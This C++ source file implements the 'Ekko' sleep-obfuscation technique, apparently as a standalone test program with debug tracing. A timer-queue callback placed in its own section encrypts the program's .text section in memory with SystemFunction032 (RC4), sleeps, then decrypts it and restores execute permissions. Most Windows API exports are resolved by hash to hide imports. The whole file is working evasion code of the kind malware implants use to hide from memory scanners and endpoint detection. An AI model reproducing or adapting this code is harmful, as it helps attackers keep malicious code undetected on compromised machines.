#include "ekko.h"
#include <windows.h>
#include <stdio.h>
#include <string.h>
#include "resolver.h"

SelfImageInfo GetSelfImageInfo() {
    SelfImageInfo info = {};
    HMODULE hSelf = GetModuleHandleW(nullptr);
    if (!hSelf) return info;
    auto* pDos = (PIMAGE_DOS_HEADER)hSelf;
    if (pDos->e_magic != IMAGE_DOS_SIGNATURE) return info;
    auto* pNt = (PIMAGE_NT_HEADERS)((BYTE*)hSelf + pDos->e_lfanew);
    if (pNt->Signature != IMAGE_NT_SIGNATURE) return info;
    auto* pSec = IMAGE_FIRST_SECTION(pNt);
    for (WORD i = 0; i < pNt->FileHeader.NumberOfSections; i++) {
        if (memcmp(pSec[i].Name, ".text", 5) == 0) {
            info.base        = (BYTE*)hSelf + pSec[i].VirtualAddress;
            info.size        = pSec[i].Misc.VirtualSize;
            info.entryRva    = pNt->OptionalHeader.AddressOfEntryPoint;
            info.numSections = pNt->FileHeader.NumberOfSections;
            return info;
        }
    }
    return info;
}

// ===== worker callback (lives in its own section, NOT in .text) =====
// It performs the whole encrypt -> sleep -> decrypt -> wakeup sequence on the
// timer thread. Because it is compiled into a dedicated section we never
// encrypt, its code stays executable while .text is encrypted.
typedef struct _EKKO_CTX {
    USTRING img;
    USTRING key;
    PVOID   imageBase;
    SIZE_T  imageSize;
    PDWORD  oldProtect;
    DWORD   jitter;
    HANDLE  hSleepEvent;
    HANDLE  hEvent;
    pVirtualProtect      vp;   // VirtualProtect
    pSystemFunction032   sf;   // SystemFunction032
    pWaitForSingleObject wfs;  // WaitForSingleObject
    pSetEvent            se;   // SetEvent
} EKKO_CTX;

__attribute__((section(".ekko"), noinline))
void EkkoWorker(EKKO_CTX* c) {
    c->vp(c->imageBase, c->imageSize, PAGE_READWRITE, c->oldProtect);
    c->sf(&c->img, &c->key);                        // encrypt
    c->wfs(c->hSleepEvent, c->jitter);              // sleep (image encrypted)
    c->sf(&c->img, &c->key);                        // decrypt
    c->vp(c->imageBase, c->imageSize, PAGE_EXECUTE_READ, c->oldProtect);
    c->se(c->hEvent);                               // wake main thread
}

static BYTE* FindSection(HMODULE h, const char* name, DWORD* outSize) {
    auto* pDos = (PIMAGE_DOS_HEADER)h;
    if (!h || pDos->e_magic != IMAGE_DOS_SIGNATURE) return nullptr;
    auto* pNt = (PIMAGE_NT_HEADERS)((BYTE*)h + pDos->e_lfanew);
    if (pNt->Signature != IMAGE_NT_SIGNATURE) return nullptr;
    auto* pSec = IMAGE_FIRST_SECTION(pNt);
    char n[8] = { 0 };
    strncpy(n, name, 8);
    for (WORD i = 0; i < pNt->FileHeader.NumberOfSections; i++) {
        if (memcmp(pSec[i].Name, n, 8) == 0) {
            if (outSize) *outSize = pSec[i].SizeOfRawData;
            return (BYTE*)h + pSec[i].VirtualAddress;
        }
    }
    return nullptr;
}

void EkkoSleep(DWORD jitter, PVOID base, SIZE_T size) {
    printf("[ekko] ENTER jitter=%lu base=%p size=%llu\n",
           jitter, base, (unsigned long long)size);

    EKKO_CTX ctx;
    memset(&ctx, 0, sizeof(ctx));

    HANDLE hTimerQueue = NULL;
    HANDLE hNewTimer   = NULL;
    DWORD  OldProtect  = 0;

    ctx.imageBase   = base;
    ctx.imageSize   = size;
    ctx.oldProtect  = &OldProtect;
    ctx.jitter      = jitter;

    // ===== resolve SystemFunction032 =====
    printf("[ekko] loading advapi32.dll...\n");
    HMODULE hAdvapi = LoadLibraryW(L"advapi32.dll");
    printf("[ekko] advapi32 loaded at %p\n", hAdvapi);

    pSystemFunction032 MySystemFunction032 = nullptr;
    if (hAdvapi) {
        MySystemFunction032 = (pSystemFunction032)GetExportByHash((PVOID)hAdvapi, H_SYSTEMFUNCTION032);
        printf("[ekko] SystemFunction032 from advapi32 = %p\n", (void*)MySystemFunction032);
    }
    if (!MySystemFunction032) {
        printf("[ekko] trying cryptsp.dll...\n");
        HMODULE hCryptsp = LoadLibraryW(L"cryptsp.dll");
        if (hCryptsp) {
            MySystemFunction032 = (pSystemFunction032)GetProcAddress(hCryptsp, "SystemFunction032");
            printf("[ekko] SystemFunction032 from cryptsp = %p\n", (void*)MySystemFunction032);
        }
    }
    if (!MySystemFunction032) {
        printf("[ekko] trying cryptbase.dll...\n");
        HMODULE hCryptbase = LoadLibraryW(L"cryptbase.dll");
        if (hCryptbase) {
            MySystemFunction032 = (pSystemFunction032)GetProcAddress(hCryptbase, "SystemFunction032");
            printf("[ekko] SystemFunction032 from cryptbase = %p\n", (void*)MySystemFunction032);
        }
    }
    if (!MySystemFunction032) {
        printf("[ekko] SystemFunction032 NOT FOUND!\n");
        return;
    }

    // ===== resolve other functions =====
    PVOID k32   = GetModuleBaseByHash(H_KERNEL32_DLL, false);
    PVOID ntdll = GetModuleBaseByHash(H_NTDLL_DLL, false);

    printf("[ekko] k32=%p ntdll=%p\n", k32, ntdll);

    if (!k32 || !ntdll) {
        printf("[ekko] module resolve FAIL\n");
        return;
    }

    pVirtualProtect        MyVirtualProtect      = (pVirtualProtect)      GetExportByHash(k32, H_VIRTUALPROTECT);
    pSetEvent              MySetEvent            = (pSetEvent)            GetExportByHash(k32, H_SETEVENT);
    pWaitForSingleObject   MyWaitForSingleObject = (pWaitForSingleObject) GetExportByHash(k32, H_WAITFORSINGLEOBJECT);
    pCreateEventW          MyCreateEventW        = (pCreateEventW)        GetExportByHash(k32, H_CREATEEVENTW);
    pCreateTimerQueue      MyCreateTimerQueue    = (pCreateTimerQueue)    GetExportByHash(k32, H_CREATETIMERQUEUE);
    pCreateTimerQueueTimer MyCreateTimerQueueTimer = (pCreateTimerQueueTimer) GetExportByHash(k32, H_CREATETIMERQUEUETIMER);

    printf("[ekko] VirtualProtect=%p SystemFunction032=%p WaitForSingleObject=%p\n",
           (void*)MyVirtualProtect, (void*)MySystemFunction032, (void*)MyWaitForSingleObject);
    printf("[ekko] SetEvent=%p CreateEventW=%p CreateTimerQueue=%p CreateTimerQueueTimer=%p\n",
           (void*)MySetEvent, (void*)MyCreateEventW, (void*)MyCreateTimerQueue, (void*)MyCreateTimerQueueTimer);

    if (!MyVirtualProtect || !MySystemFunction032 || !MyWaitForSingleObject ||
        !MySetEvent || !MyCreateEventW || !MyCreateTimerQueue || !MyCreateTimerQueueTimer) {
        printf("[ekko] resolve exports FAIL\n");
        return;
    }

    // ===== key + image USTRINGs =====
    BYTE keyBuf[16] = { 0 };
    for (int i = 0; i < 16; i++) keyBuf[i] = (BYTE)(GetTickCount64() + i) & 0xFF;

    ctx.key.Buffer        = keyBuf;
    ctx.key.Length        = 16;
    ctx.key.MaximumLength = 16;

    ctx.img.Buffer        = base;
    ctx.img.Length        = (ULONG)size;
    ctx.img.MaximumLength = (ULONG)size;

    ctx.vp  = MyVirtualProtect;
    ctx.sf  = MySystemFunction032;
    ctx.wfs = MyWaitForSingleObject;
    ctx.se  = MySetEvent;

    printf("[ekko] ImageBase=%p ImageSize=%lu key=%02X%02X...\n",
           base, (ULONG)size, keyBuf[0], keyBuf[1]);

    // ===== make the worker section executable (it is NOT .text, so it is never encrypted) =====
    DWORD ekkoSize = 0;
    BYTE* ekkoSec  = FindSection(GetModuleHandleW(nullptr), ".ekko", &ekkoSize);
    printf("[ekko] .ekko section=%p size=%lu\n", (void*)ekkoSec, ekkoSize);
    if (ekkoSec && ekkoSize) {
        DWORD old = 0;
        MyVirtualProtect(ekkoSec, ekkoSize, PAGE_EXECUTE_READ, &old);
    }

    // ===== events + queue =====
    ctx.hEvent      = MyCreateEventW(NULL, FALSE, FALSE, NULL);
    ctx.hSleepEvent = MyCreateEventW(NULL, FALSE, FALSE, NULL);
    hTimerQueue     = MyCreateTimerQueue();

    printf("[ekko] hEvent=%p hSleepEvent=%p hTimerQueue=%p\n",
           ctx.hEvent, ctx.hSleepEvent, hTimerQueue);

    if (!ctx.hEvent || !ctx.hSleepEvent || !hTimerQueue) {
        printf("[ekko] create event/queue FAIL\n");
        if (ctx.hEvent) CloseHandle(ctx.hEvent);
        if (ctx.hSleepEvent) CloseHandle(ctx.hSleepEvent);
        if (hTimerQueue) DeleteTimerQueue(hTimerQueue);
        return;
    }

    // ===== schedule the worker on the timer thread =====
    printf("[ekko] queueing worker timer (100 ms)...\n");
    if (!MyCreateTimerQueueTimer(&hNewTimer, hTimerQueue,
            (WAITORTIMERCALLBACK)EkkoWorker, &ctx, 100, 0, WT_EXECUTEINTIMERTHREAD)) {
        printf("[ekko] CreateTimerQueueTimer FAIL err=%lu\n", GetLastError());
        CloseHandle(ctx.hEvent);
        CloseHandle(ctx.hSleepEvent);
        DeleteTimerQueue(hTimerQueue);
        return;
    }

    printf("[ekko] waiting hEvent (INFINITE)...\n");
    DWORD t1 = GetTickCount();
    MyWaitForSingleObject(ctx.hEvent, INFINITE);
    DWORD t2 = GetTickCount();
    printf("[ekko] hEvent signaled, waited=%lu ms\n", t2 - t1);

    printf("[ekko] cleanup...\n");
    CloseHandle(ctx.hEvent);
    CloseHandle(ctx.hSleepEvent);
    DeleteTimerQueue(hTimerQueue);
    printf("[ekko] EXIT\n");
}

int main() {
    setvbuf(stdout, nullptr, _IONBF, 0);

    printf("[main] START\n");

    SelfImageInfo self = GetSelfImageInfo();
    printf("[main] self.base=%p self.size=%llu\n",
           self.base, (unsigned long long)self.size);

    if (!self.base || self.size == 0) {
        printf("[main] bad image info\n");
        return 1;
    }

    for (int i = 0; i < 3; i++) {
        printf("[main] EkkoSleep #%d (5000 ms)\n", i + 1);
        DWORD t1 = GetTickCount();
        EkkoSleep(5000, self.base, self.size);
        DWORD t2 = GetTickCount();
        printf("[main] EkkoSleep #%d done (elapsed=%lu ms)\n", i + 1, t2 - t1);
    }

    printf("[main] EXIT\n");
    return 0;
}
